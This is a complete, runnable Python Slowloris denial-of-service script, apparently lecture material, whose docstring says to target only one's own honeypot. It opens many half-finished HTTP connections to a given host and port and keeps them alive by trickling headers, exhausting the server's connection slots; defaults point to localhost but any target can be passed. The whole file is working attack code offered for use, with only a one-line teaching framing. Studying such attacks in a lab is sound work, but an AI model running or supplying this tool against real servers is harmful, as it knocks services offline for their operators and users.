"""Slowloris — Lecture 4 partial-request DoS. Target only your own honeypot."""
import argparse
import socket
import time


def slowloris(host, port, sockets_n=150, hold=60):
    socks = []
    print(f"opening {sockets_n} half-connections to {host}:{port} …")
    for i in range(sockets_n):
        try:
            c = socket.create_connection((host, port), 5)
            c.sendall(f"GET /?{i} HTTP/1.1\r\nHost: {host}\r\n".encode())
            socks.append(c)
        except OSError:
            pass
    print(f"{len(socks)} sockets open — trickling headers for {hold}s")
    end = time.time() + hold
    try:
        while time.time() < end:
            alive = 0
            for c in socks:
                try:
                    c.sendall(b"X-slow: 1\r\n")
                    alive += 1
                except OSError:
                    pass
            print(f"  alive: {alive}/{len(socks)}", end="\r")
            time.sleep(5)
    finally:
        for c in socks:
            try:
                c.close()
            except OSError:
                pass
    print("\ndone")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--sockets", type=int, default=150)
    ap.add_argument("--hold", type=int, default=60)
    a = ap.parse_args()
    slowloris(a.host, a.port, a.sockets, a.hold)
